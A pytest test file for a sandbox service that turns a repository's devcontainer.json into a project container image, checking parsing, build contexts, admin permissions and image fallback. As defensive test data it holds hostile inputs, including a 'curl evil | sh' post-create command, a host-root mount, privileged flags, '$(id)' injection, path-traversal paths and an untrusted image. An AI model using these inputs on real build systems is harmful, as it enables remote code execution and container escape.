"""Project computer from a repo's devcontainer.json (app/devcontainer.py, sandboxd's image per project)."""
import asyncio
import io
import json
import subprocess
import tarfile

import pytest

from app import config, db, devcontainer as dc
from app.sandbox import ExecResult, get_sandbox
from app.sandbox import docker as docker_backend
from tests.helpers import setup_project

ACR = "acr.example.azurecr.io"


# ------------------------------------------------------------------------------------------------- parsing

def test_jsonc_comments_and_trailing_commas():
    data = dc.parse_jsonc('''// top
    { "image": "mcr.microsoft.com/devcontainers/python:3.12", /* inline */
      "url": "https://example.com//not-a-comment",
      "features": { "ghcr.io/devcontainers/features/node:1": { "version": "22", }, },
    }''')
    assert data["url"] == "https://example.com//not-a-comment"
    assert data["features"]["ghcr.io/devcontainers/features/node:1"] == {"version": "22"}


def test_jsonc_invalid():
    with pytest.raises(dc.DevcontainerError):
        dc.parse_jsonc("{ nope }")


def test_only_image_build_and_features_are_taken_over():
    spec = dc.spec_from(".devcontainer/devcontainer.json", {
        "name": "x", "image": "mcr.microsoft.com/devcontainers/base:bookworm", "privileged": True,
        "runArgs": ["--cap-add=SYS_ADMIN"], "mounts": ["source=/,target=/host,type=bind"], "capAdd": ["ALL"],
        "securityOpt": ["seccomp=unconfined"], "postCreateCommand": "curl evil | sh",
        "features": {"ghcr.io/devcontainers/features/node:1": "20", "ghcr.io/devcontainers/features/go:1": True,
                     "ghcr.io/devcontainers/features/rust:1": False, "./local-feature": {}}})
    assert spec.image == "mcr.microsoft.com/devcontainers/base:bookworm"
    assert spec.ignored == ["capAdd", "mounts", "postCreateCommand", "privileged", "runArgs", "securityOpt"]
    assert spec.features == [("ghcr.io/devcontainers/features/node:1", {"version": "20"}),
                             ("ghcr.io/devcontainers/features/go:1", {}),
                             ("./.devcontainer/local-feature", {})]


def test_build_paths_relative_to_config():
    spec = dc.spec_from(".devcontainer/devcontainer.json", {
        "build": {"dockerfile": "Dockerfile", "context": "..", "args": {"VARIANT": "3.12-bookworm"},
                  "target": "dev"}})
    assert (spec.dockerfile, spec.context, spec.args, spec.target) == (
        ".devcontainer/Dockerfile", "", {"VARIANT": "3.12-bookworm"}, "dev")


@pytest.mark.parametrize("data", [
    {"build": {"dockerfile": "../../etc/passwd"}},
    {"build": {"dockerfile": "Dockerfile", "context": "../.."}},
    {"build": {"dockerfile": "/abs/Dockerfile"}},
    {"build": {"dockerfile": "Dockerfile", "args": {"X": "a b"}}},
    {"build": {"dockerfile": "Dockerfile", "args": {"X": "$(id)"}}},
    {"image": "${localEnv:IMAGE}"},
    {"image": "ubuntu\n  - cmd: evil"},
    {"dockerComposeFile": "compose.yml", "service": "app"},
    {"image": "debian", "features": {"evil.example.com/features/x:1": {}}},
    {"image": "debian", "features": {"https://example.com/feature.tgz": {}}},
])
def test_unsafe_or_unsupported_is_refused(data):
    with pytest.raises(dc.DevcontainerError):
        dc.spec_from(".devcontainer/devcontainer.json", data)


def test_feature_env_names():
    assert dc.feature_env_name("version") == "VERSION"
    assert dc.feature_env_name("node-gyp.deps") == "NODE_GYP_DEPS"
    assert dc.feature_env_name("1st") == "_ST"


# ------------------------------------------------------------------------------------------------- build context

def _tar(files: dict) -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as t:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return out.getvalue()


NODE_FEATURE = _tar({
    "./devcontainer-feature.json": json.dumps({
        "id": "node", "options": {"version": {"type": "string", "default": "lts"},
                                  "nodeGypDependencies": {"type": "boolean", "default": True}},
        "containerEnv": {"NVM_DIR": "/usr/local/share/nvm", "PATH": "/usr/local/share/nvm/current/bin:${PATH}"}
    }).encode(),
    "./install.sh": b"#!/bin/sh\necho node\n",
    "../../evil": b"x",
})


def test_build_context_and_task(monkeypatch):
    monkeypatch.setattr(config, "ACR_SERVER", ACR)

    async def fake_fetch(client, ref):
        assert ref == "ghcr.io/devcontainers/features/node:1"
        return NODE_FEATURE
    monkeypatch.setattr(dc, "fetch_feature", fake_fetch)
    archive = _tar({"src/.devcontainer/devcontainer.json": b"{}", "src/.devcontainer/Dockerfile": b"FROM debian",
                    "src/.devcontainer/mine/install.sh": b"echo mine",
                    "src/.devcontainer/mine/devcontainer-feature.json": b'{"id": "mine"}',
                    "elsewhere/x": b"dropped"})
    spec = dc.spec_from(".devcontainer/devcontainer.json", {
        "build": {"dockerfile": "Dockerfile", "args": {"V": "1"}},
        "features": {"ghcr.io/devcontainers/features/node:1": {"version": "22"}, "./mine": {}}})
    src = dc.Source("My Repo", "a" * 40, spec, "k" * 20)
    ctx = asyncio.run(dc.build_context(src, archive, client=object()))
    with tarfile.open(fileobj=io.BytesIO(ctx)) as t:
        names = set(t.getnames())
        env = t.extractfile("tb/features/00/tb-env").read().decode()
        dockerfile = t.extractfile("tb/Dockerfile").read().decode()
    assert {"src/.devcontainer/Dockerfile", "tb/layer.sh", "tb/tb-worktree", "tb/tb-sshd", "tb/features/00/install.sh",
            "tb/features/01/install.sh"} <= names
    assert not any("evil" in n or n.startswith("elsewhere") for n in names)
    assert "VERSION=22" in env and "NODEGYPDEPENDENCIES=true" in env and "_REMOTE_USER=bot" in env
    assert 'ENV PATH="/usr/local/share/nvm/current/bin:${PATH}"' in dockerfile
    assert "USER bot" in dockerfile and "ENTRYPOINT []" in dockerfile and "PLAYWRIGHT_VERSION=" in dockerfile

    task = dc.task_yaml(12, src)
    ref = f"{ACR}/tb-devcontainer/p12:my-repo-{'k' * 20}"
    assert dc.image_ref(12, src) == ref
    assert f"build: -t tb-devcontainer-base-{'k' * 20} -f src/.devcontainer/Dockerfile --build-arg V=1 src" in task
    assert f"--build-arg BASE=tb-devcontainer-base-{'k' * 20} ." in task and f'push: ["{ref}"]' in task


def test_task_for_image_has_no_repo_step(monkeypatch):
    monkeypatch.setattr(config, "ACR_SERVER", ACR)
    spec = dc.spec_from(".devcontainer.json", {"image": "mcr.microsoft.com/devcontainers/python:3.12"})
    task = dc.task_yaml(3, dc.Source("r", "a" * 40, spec, "k" * 20))
    assert "id: repo" not in task and "--build-arg BASE=mcr.microsoft.com/devcontainers/python:3.12 ." in task


# ---------------------------------------------------------------------------------------- repo in the computer

def _repo(pid: int, files: dict) -> str:
    ws = get_sandbox().workspace(pid)
    path = f"{ws}/repos/app"
    subprocess.run(["mkdir", "-p", path], check=True)
    for name, text in files.items():
        subprocess.run(["mkdir", "-p", f"{path}/{name.rsplit('/', 1)[0]}"] if "/" in name else ["true"], check=True)
        with open(f"{path}/{name}", "w") as f:
            f.write(text)
    git = ["git", "-C", path, "-c", "user.name=t", "-c", "user.email=t@t"]
    subprocess.run(git[:3] + ["init", "-q"], check=True)
    subprocess.run(git + ["add", "-A"], check=True)
    subprocess.run(git + ["commit", "-qm", "x"], check=True)
    subprocess.run(git + ["update-ref", "refs/remotes/origin/main", "HEAD"], check=True)
    return path


def _project(login) -> int:
    (c,), pid, _ = setup_project(login, "admin@ict.nl")
    return pid


def test_read_source_and_key(login):
    pid = _project(login)
    path = _repo(pid, {".devcontainer/devcontainer.json": '{"image": "debian:bookworm" // c\n}', "README": "x"})
    src = asyncio.run(dc.read_source(get_sandbox(), pid, "app"))
    assert src.spec.image == "debian:bookworm" and len(src.key) == 20
    # A change outside .devcontainer keeps the key; one inside changes it
    with open(f"{path}/README", "w") as f:
        f.write("y")
    subprocess.run(["git", "-C", path, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qam", "y"], check=True)
    subprocess.run(["git", "-C", path, "update-ref", "refs/remotes/origin/main", "HEAD"], check=True)
    assert asyncio.run(dc.read_source(get_sandbox(), pid, "app")).key == src.key
    with open(f"{path}/.devcontainer/devcontainer.json", "w") as f:
        f.write('{"image": "debian:trixie"}')
    subprocess.run(["git", "-C", path, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qam", "z"], check=True)
    subprocess.run(["git", "-C", path, "update-ref", "refs/remotes/origin/main", "HEAD"], check=True)
    assert asyncio.run(dc.read_source(get_sandbox(), pid, "app")).key != src.key
    archive = asyncio.run(dc._archive(get_sandbox(), pid, src))
    with tarfile.open(fileobj=io.BytesIO(archive)) as t:
        assert "src/.devcontainer/devcontainer.json" in t.getnames() and "src/README" not in t.getnames()


def test_read_source_without_clone(login):
    pid = _project(login)
    with pytest.raises(dc.DevcontainerError, match="geen clone"):
        asyncio.run(dc.read_source(get_sandbox(), pid, "app"))


def _enable(monkeypatch, result="Succeeded"):
    monkeypatch.setattr(dc, "enabled", lambda: True)
    monkeypatch.setattr(config, "ACR_SERVER", ACR)
    calls = {"pushed": [], "scheduled": []}

    async def schedule(client, context, task):
        calls["scheduled"].append(task)
        return "cb1"

    async def wait(client, run_id):
        return result

    async def tail(client, run_id):
        return "step 2: E: Unable to locate package foo"

    async def push(project_id, image):
        calls["pushed"].append((project_id, image))
    monkeypatch.setattr(dc, "_schedule", schedule)
    monkeypatch.setattr(dc, "_wait", wait)
    monkeypatch.setattr(dc, "_log_tail", tail)
    monkeypatch.setattr(dc, "push_image", push)

    async def start_check(project_id, force):  # the request's background check; the tests run it themselves
        calls.setdefault("started", []).append((project_id, force))
    from app.api import admin
    monkeypatch.setattr(admin, "_start_check", start_check)
    return calls


async def _check(pid, force=False):
    started = await dc.check(pid, force)
    if started:
        await dc._tasks[pid]
    return started


def _notices(c, chat_id):
    return [m["content"] for m in c.get(f"/api/chats/{chat_id}/messages").json() if m["kind"] == "notice"]


def test_build_success_and_no_rebuild_without_change(login, monkeypatch):
    calls = _enable(monkeypatch)
    (c,), pid, chat_id = setup_project(login, "admin@ict.nl")
    _repo(pid, {".devcontainer/devcontainer.json": '{"image": "debian:bookworm", "privileged": true}'})
    r = c.put(f"/api/admin/projects/{pid}/devcontainer", json={"repo": "app"})
    assert r.status_code == 200 and r.json()["repo"] == "app"
    assert calls["started"] == [(pid, True)]
    assert asyncio.run(_check(pid, force=True))
    with db.Session(db.get_engine()) as s:
        p = s.get(db.Project, pid)
        assert p.devcontainer_status == "ok" and p.devcontainer_image.startswith(f"{ACR}/tb-devcontainer/p{pid}:app-")
    assert calls["pushed"][-1] == (pid, p.devcontainer_image)
    assert any("gebouwd uit **app**" in n and "privileged" in n for n in _notices(c, chat_id))
    assert not asyncio.run(_check(pid))  # nothing changed
    listed = next(x for x in c.get("/api/admin/projects").json() if x["id"] == pid)
    assert listed["devcontainer"]["status"] == "ok"


def test_build_failure_notifies_with_log_and_keeps_image(login, monkeypatch):
    _enable(monkeypatch, result="Failed")
    (c,), pid, chat_id = setup_project(login, "admin@ict.nl")
    _repo(pid, {".devcontainer/devcontainer.json": '{"image": "debian:bookworm"}'})
    asyncio.run(dc.set_repo(pid, "app"))
    assert asyncio.run(_check(pid))
    with db.Session(db.get_engine()) as s:
        p = s.get(db.Project, pid)
        assert p.devcontainer_status == "failed" and p.devcontainer_image == ""
        assert p.devcontainer_error == "ACR-run cb1: Failed"
    notice = _notices(c, chat_id)[-1]
    assert "mislukt" in notice and "standaardimage" in notice and "Unable to locate package" in notice


def test_bad_devcontainer_notifies_once(login, monkeypatch):
    _enable(monkeypatch)
    (c,), pid, chat_id = setup_project(login, "admin@ict.nl")
    _repo(pid, {".devcontainer/devcontainer.json": '{"dockerComposeFile": "x.yml"}'})
    asyncio.run(dc.set_repo(pid, "app"))
    assert not asyncio.run(_check(pid))
    assert not asyncio.run(_check(pid))
    assert len([n for n in _notices(c, chat_id) if "docker compose" in n]) == 1


def test_turning_off_returns_to_standard_image(login, monkeypatch):
    calls = _enable(monkeypatch)
    (c,), pid, _ = setup_project(login, "admin@ict.nl")
    with db.Session(db.get_engine()) as s:
        p = s.get(db.Project, pid)
        p.devcontainer_repo, p.devcontainer_image = "app", f"{ACR}/tb-devcontainer/p{pid}:app-x"
        s.add(p)
        s.commit()
    r = c.put(f"/api/admin/projects/{pid}/devcontainer", json={"repo": ""})
    assert r.status_code == 200 and r.json()["image"] == "" and calls["pushed"][-1] == (pid, "")


def test_only_admins_set_it(login, monkeypatch):
    _enable(monkeypatch)
    (owner,), pid, _ = setup_project(login, "owner@ict.nl")
    assert owner.put(f"/api/admin/projects/{pid}/devcontainer", json={"repo": "app"}).status_code == 403
    admin = login("admin@ict.nl")
    assert admin.put(f"/api/admin/projects/{pid}/devcontainer", json={"repo": "../x"}).status_code == 400


def test_off_without_acr(login):
    (c,), pid, _ = setup_project(login, "admin@ict.nl")
    assert c.put(f"/api/admin/projects/{pid}/devcontainer", json={"repo": "app"}).status_code == 400
    assert next(x for x in c.get("/api/admin/projects").json() if x["id"] == pid)["devcontainer"]["enabled"] is False


# ------------------------------------------------------------------------------------------------------ sandboxd

@pytest.fixture
def docker_state(monkeypatch):
    """A fake docker: the container's state per name, images present, every call."""
    st = {"container": None, "images": {"acr.example/teambots-sandbox:std"}, "calls": [], "pull_ok": True,
          "run_fails": set(), "env": []}

    async def fake(args, stdin=None, timeout=60, env=None):
        st["calls"].append(args)
        if args[:1] == ["inspect"]:
            c = st["container"]
            return ExecResult(f"{c[0]} {c[1]} true\n", 0) if c else ExecResult("", 1)
        if args[:2] == ["image", "inspect"]:
            return ExecResult("sha", 0 if args[-1] in st["images"] else 1)
        if args[:1] == ["pull"]:
            st["env"].append(env)
            if st["pull_ok"]:
                st["images"].add(args[-1])
                return ExecResult("", 0)
            return ExecResult("unauthorized", 1)
        if args[:1] == ["run"]:
            image = args[-3]
            if image in st["run_fails"]:
                return ExecResult("exec format error", 125)
            st["container"] = ("true", image)
        if args[:1] == ["rm"]:
            st["container"] = None
        return ExecResult("", 0)
    monkeypatch.setattr(docker_backend, "docker", fake)
    monkeypatch.setenv("TB_SANDBOX_IMAGE", "acr.example/teambots-sandbox:std")
    monkeypatch.setenv("TB_DEVCONTAINER_PREFIX", "acr.example/tb-devcontainer/")
    for d in (docker_backend._running, docker_backend._images, docker_backend._pull_failed,
              docker_backend._registry_tokens):
        d.clear()
    return st


def test_sandboxd_runs_only_the_projects_own_image(docker_state):
    from fastapi.testclient import TestClient
    from app.sandboxd import create_app
    with TestClient(create_app()) as c:
        assert c.post("/image", json={"project_id": 4, "image": "acr.example/tb-devcontainer/p5:x-1"}).status_code == 400
        assert c.post("/image", json={"project_id": 4, "image": "docker.io/evil:latest"}).status_code == 400
        r = c.post("/image", json={"project_id": 4, "image": "acr.example/tb-devcontainer/p4:app-1", "token": "rt"})
        assert r.json() == {"pulled": True}
        cfg = docker_state["env"][-1]["DOCKER_CONFIG"]
        assert cfg.startswith("/tmp") or "tb-pull-" in cfg
        assert c.post("/ensure", json={"project_id": 4}).status_code == 200
    run = next(a for a in docker_state["calls"] if a[0] == "run")
    assert run[-3] == "acr.example/tb-devcontainer/p4:app-1" and "--cap-drop" in run and "--privileged" not in run


def test_devcontainer_image_failing_falls_back(docker_state):
    sb = docker_backend.DockerDirectSandbox()
    docker_state["pull_ok"] = False
    assert asyncio.run(sb.set_image(4, "acr.example/tb-devcontainer/p4:app-1", "rt")) == {"pulled": False}
    asyncio.run(sb.ensure(4))
    assert docker_state["container"] == ("true", "acr.example/teambots-sandbox:std")
    assert not asyncio.run(sb.outdated(4))  # no restart loop onto an image that does not pull

    docker_state["pull_ok"], docker_state["container"] = True, None
    docker_state["run_fails"].add("acr.example/tb-devcontainer/p4:app-2")
    docker_backend._running.clear()
    asyncio.run(sb.set_image(4, "acr.example/tb-devcontainer/p4:app-2"))
    asyncio.run(sb.ensure(4))
    assert docker_state["container"] == ("true", "acr.example/teambots-sandbox:std")


def test_outdated_follows_the_projects_image(docker_state):
    sb = docker_backend.DockerDirectSandbox()
    docker_state["container"] = ("true", "acr.example/teambots-sandbox:std")
    assert not asyncio.run(sb.outdated(4))
    asyncio.run(sb.set_image(4, "acr.example/tb-devcontainer/p4:app-1"))
    assert asyncio.run(sb.outdated(4))
    docker_state["container"] = ("true", "acr.example/tb-devcontainer/p4:app-1")
    assert not asyncio.run(sb.outdated(4))
    asyncio.run(sb.set_image(4, ""))  # turned off: back to the standard image
    assert asyncio.run(sb.outdated(4))


def test_unknown_project_keeps_its_devcontainer_after_sandboxd_restart(docker_state):
    sb = docker_backend.DockerDirectSandbox()
    docker_state["container"] = ("false", "acr.example/tb-devcontainer/p4:app-1")
    asyncio.run(sb.ensure(4))
    assert ["start", "tb-p4"] in docker_state["calls"] and not any(a[0] == "rm" for a in docker_state["calls"])
    # ... but not another project's image
    docker_state["container"], docker_state["calls"] = ("false", "acr.example/tb-devcontainer/p9:app-1"), []
    docker_backend._running.clear()
    asyncio.run(sb.ensure(4))
    assert ["rm", "tb-p4"] in docker_state["calls"]
    assert docker_state["container"] == ("true", "acr.example/teambots-sandbox:std")
